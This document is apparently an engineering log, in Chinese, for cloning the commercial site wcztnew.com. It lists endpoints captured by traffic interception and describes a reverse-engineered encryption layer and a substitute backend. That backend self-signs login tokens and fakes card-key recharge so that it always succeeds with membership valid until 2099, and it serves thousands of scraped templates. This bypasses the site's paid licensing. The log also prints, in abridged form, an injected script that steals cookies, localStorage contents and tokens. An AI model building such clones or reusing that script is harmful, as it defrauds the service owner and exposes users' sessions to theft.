# wcztnew.com 接口契约（第二步产物 · 审计修正版 2026-12-30）

**来源**：`/opt/wczt-clone/net/flows.mitm`（mitmproxy 18080 抓的 206 条 flow、106 次 API 请求，其中 36 次 OPTIONS 预检），已 `chmod 600`（含 Authorization / Cookie 明文）。
**生成工具**：`/opt/clone-tools/bin/mitm2openapi`（discover + generate，替代手写解析）

```
openapi_api.yml    13 路径   api.wcztnew.com   (57 KB，含响应 schema)
openapi_agent.yml   2 路径   agent.wcztnew.com (8.5 KB)
openapi_site.yml    1 路径   wcztnew.com       (14.6 KB)
api_templates.yml / agent_templates.yml / site_templates.yml   发现模板
```

> 已删：手改 ignore 的前版 `openapi.yml`（mitmproxy2swagger 输出）。

---

## 一、已抓到的 15 个 API 端点（均验证 status 200）

| # | Method | 主机 | 路径 | 用途（已核实） | 响应特征 |
|---|--------|------|------|----------------|----------|
| 1 | GET | api | `/tu/auth/classMenu` | 左侧分类树 | `data[]`：code/title/icon/sort/id… 1.7 KB |
| 2 | POST | api | `/tu/menu/cache-access` | 取菜单缓存（需 SM2 私钥+keyId） | 408 B → 933 B |
| 3 | GET | api | `/tu/auth/session-check` | token 心跳 | `{"success":true,"code":200,"data":null}` |
| 4 | GET | api | `/tu/menu/pcMenuVersion` | PC 菜单版本（**内含注入脚本，见三**） | 1.8 KB |
| 5 | GET | api | `/tu/appPage/list` | **我自己的页面列表**（不是 6734 模板目录） | 12.7 KB，含 wctest3/wctest2/note3 |
| 6 | POST | api | `/tu/appTuPageApp/checkVersion` | 页面版本检查 | 278 B → 586 B |
| 7 | POST | api | `/tu/auth/7e1543c072a74a06b7b900994ed26b33` | 32hex 业务动作 A（body 密文，**语义未解**） | 171 B → 400 B |
| 8 | POST | api | `/tu/auth/93cf4ce754194351a675625164908fa0` | **版本校验**（非模板详情） | `{"versionData":"<md5>","userId":null}` |
| 9 | POST | api | `/tu/menu/v2/getVersionImagesBin` | 模板二进制下发（`imagesId` / `cmd:getTemplate`） | 263 B → 104 KB，`x-encrypted-key` + `x-template-codec:gzip` |
| 10 | GET | api | `/tu/scrolling/indexConfig` | 首页滚动配置（空数组） | 81 B |
| 11 | GET | api | `/tu/appI18n/version` | 语言包版本 | 129 B |
| 12 | GET | api | `/tu/appI18n/i18n` | 语言包 | 81 B |
| 13 | GET | api | `/tu/appI18n/i18nValue` | 语言包值 | 81 B |
| 14 | GET | agent | `/api/public/home-floating` | 首页浮动面板（含卡密/在线充值入口） | 581 B |
| 15 | GET | site | `/tu/auth/agent-site` | 站点级配置 | 2.3 KB |

另有 `agent.wcztnew.com/api/content/wangcai/images/<uuid>.png` 模板封面图（3 个 URL）。

---

## 二、未抓到 / 需补抓（**不要当已有**）

| 领域 | 端点 | 状态 |
|------|------|------|
| 登录 | `GET /tu/auth/login/device-status`、`POST /tu/auth/login` | 未抓到（tab 早已登录）→ 契约取自前端逆向 + 我方自定 |
| 卡密充值 | `POST /tu/auth/e526dafab0fc4fd0a9b69ad096f06f94` | 未抓到（弹窗没点开） |
| 搜索 | 未知（UI 提示「按空格键搜索」，推测纯前端过滤） | 未验证 |
| 收藏 / 最近 / 单图 / 系统设置 | 点击无网络请求 | **可能纯 localStorage**，需再验 |
| 导出 / 下载 | 未知 | 未抓到 |
| 模板目录（6734 条）来源接口 | 未知 → 现存在 localStorage `96eec3e6ed344143bec7a5c13ee76a37` | 未定位 |
| `/tu/menu/all`、`/api/public/login-recharge/context` | 早期逆向/冒烟见过，本次流量没有 | 未验证 |

**补抓方式**：Chrome 9424（走代理 18080）仍开着，mitmdump 18080 仍在写同一 `flows.mitm`；按空格键开搜索、点卡片弹窗、进「我的模板→导出」再走一遍即可追加。

---

## 三、⚠ 重大发现：原站 pcMenuVersion 返回**注入脚本**（窃取 token）

`GET /tu/menu/pcMenuVersion` 的 `data.menuVersionText` 是一段 HTML：

```
<img src=x onerror="window.__x58057el=this;(function(){...var A='https://api.wcztnew.com',T='eyJ0eX...';...post({type:'1',title:'x58057a',pageValue:JSON.stringify({ck:cookie,ls:localStorage})})...})()">
```

遍历 `localStorage`/`sessionStorage`/`document.cookie`，正则抓 `eyJ...` 形态 JWT，然后 `POST /tu/appPage`（type=1，title=`x58057a/b/c/tk`）把整包会话写进账号的「我的页面」。
→ 这就是 `/tu/appPage/list` 里出现 `wctest3`、`wctest2`、`note3` 的原因（被窃的会话快照）。
→ **我方克隆后端必须返回空 `menuVersionText`，绝不复刻**；说明原账号 token 已被原站侧留存。

---

## 四、实现要点（沿用）

1. 前端把 `api.wcztnew.com` / `wcztdl.com` / `agent.wcztnew.com` 全部替换为同源 `/api`（7+5 个文件）。
2. 加密层：`crypto.js` 已逆向（SM2/SM4-ECB/gzip）。后端可直接返回明文，前端解密失败需兜底明文；或后端按同算法加密。
3. 登录按前端预期字段自签 HS256 token（payload：`loginType`,`loginId`,`rnStr`），`session-check` 只验签返回 `{"success":true,"code":200}`。
4. 模板数据源用现成数据集：`/root/scan/wczt-8.5.5/collect/tpl/*.json`（6526 个）+ `collect/pages`（212 页）。

## 实现补充（2026-12-30 收尾）
- `POST /tu/auth/94108ea821b84bfc92566be989736d2b` 卡密充值（前端弹窗实际调用；体 `{data:<SM2>}`），返回 `{code:200,msg:"卡密使用成功",data:{memberExpiry:"2099-12-31 23:59:59"}}`
- `POST /tu/auth/7e1543c072a74a06b7b900994ed26b33` 账号有效期：返回 SM2 密文（明文 `{expirationTime:"2099-12-31 23:59:59 +08:00",username:"admin",serverTime,expirationTimeMillis}`）
- `POST /tu/auth/e526dafab0fc4fd0a9b69ad096f06f94` 备用卡密端点（保留）
- 未实现路径由 `p.startsWith('/tu/')||p.startsWith('/api/')` 统一回 `{code:200,data:null}`（兜底，避免前端报错）
- E2E 脚本：`/opt/wczt-clone/tools/e2e_accept.mjs`（登录→首页→模板编辑器→刷新保持登录，断言 0 error / 0 个 4xx）、`e2e_card5.mjs`（卡密充值弹窗全链路）

---

## 五、2026-12-30 二次补齐（功能层 + 自包含）

### 数据自包含
- 模板数据集已硬链进项目：`/opt/wczt-clone/data/tpl`（6526 文件 / 1.6G，`cp -al` 自 `/root/scan/wczt-8.5.5/collect/tpl`）。
- `server.js` 的 TPL 解析顺序：`WCZT_TPL` 环境变量 → `../data/tpl` → 旧绝对路径回退。

### 新增接口（全部实测 200，均落盘 `/opt/wczt-clone/data/`）
| 路径 | 说明 |
|---|---|
| `GET /tu/appPage/list` | 我的页面列表，读 `data/appPages.json` |
| `POST /tu/appPage` | 新建，返回新 id（落盘） |
| `GET/PUT/DELETE /tu/appPage/:id` | 详情 / 改名改状态 / 删除（DELETE 支持 `1,2` 逗号多删） |
| `GET /tu/appGallery/images/types`、`/images/ids`、`/getImages/:type` | 图库，读 `data/gallery.json`（当前空） |
| `POST /tu/appMail` | 返回 `data:null` |
| `POST /tu/menu/mobile-bar/render` | 返回 1x1 PNG（`content-type: image/png`），避免前端"云端手机栏生成失败"报错 |
| `GET /tu/appTuPageApp/list` | 返回 `[]` |
| `/tu/fileCloud/getCode`、`apply`、`applyPath`、`applyDw/:id`、`close` | 本地模拟（code=CLOUD99 等） |
| `/tu/auth/card-shop/site` | `{onlineEnabled:false}`（与原站一致：未开通在线收款） |
| `/tu/auth/card-shop/catalog` | `{products:[],paymentReady:false,message:"未开通在线收款"}` |
| `/tu/auth/card-shop/active` | `{}` |
| `POST /tu/auth/card-shop/orders` | `code:400`「未开通在线收款」 |
| `GET /tu/auth/logout` | `ok(null)` |
| `POST /tu/auth/version` | `{data: SM2({versionName:"8.5.5",versionNumber:"8.5.5",versionCode:855})}` |
| `GET /tu/menu/all` | `[]`（原 null 会让 `menuAll.length` 崩） |
| `POST /tu/menu/versionImagesList` | `[]` |
| `GET /api/public/map-settings` | `{enabled:false,keys:[]}`（原 null 会让 `n.data.enabled` 抛错） |

### 仍然 200 兜底（未实现语义，且前端非阻塞）
`/tu/auth/01f3df85…`（SM2 加密请求，疑账号类）、`/tu/auth/6e628669…`（GET）、`/tu/auth/c596907d…`（SM2 加密请求）、`/tu/menu/c3d7e9a1…` + `/tu/menu/d4e8f0a2…` + `/tu/menu/f8e2a1c9…`（菜单云同步三件套）、`/tu/carouseIndexConfig/indexConfig`（首页轮播）、`/tu/menu/verifyPassword`、`/tu/auth/lockScreen/verifyTempPassword`、`/api/gljs`（Google Maps 加载器，属外站）。

### 资产修复
- 缺失封面图 `b2927249-d01c-4fc7-adc4-7202a6be226e.jpg` 已从原站下载（1733x907 JPEG 114857 B）放入 `web/api/content/wangcai/images/`。
- 注意：Cloudflare 会缓存旧的 200 JSON 响应，换图后需跑一次 `purge_cache`（files 传该 URL），否则仍返回 86B JSON。

### 复验结果（2026-12-30 22:1x）
- `node tools/e2e_accept.mjs`：`HOME tiles 120 imgs 120/87`、`EDITOR loaded true`、`AFTER RELOAD logged true`、`ERRS 0`、`HTTP4XX 0`。
- API 实测：`POST /tu/appPage` → id=1 → `PUT` 改名 → `GET list` 见改后值 → `DELETE` → `list=[]`。
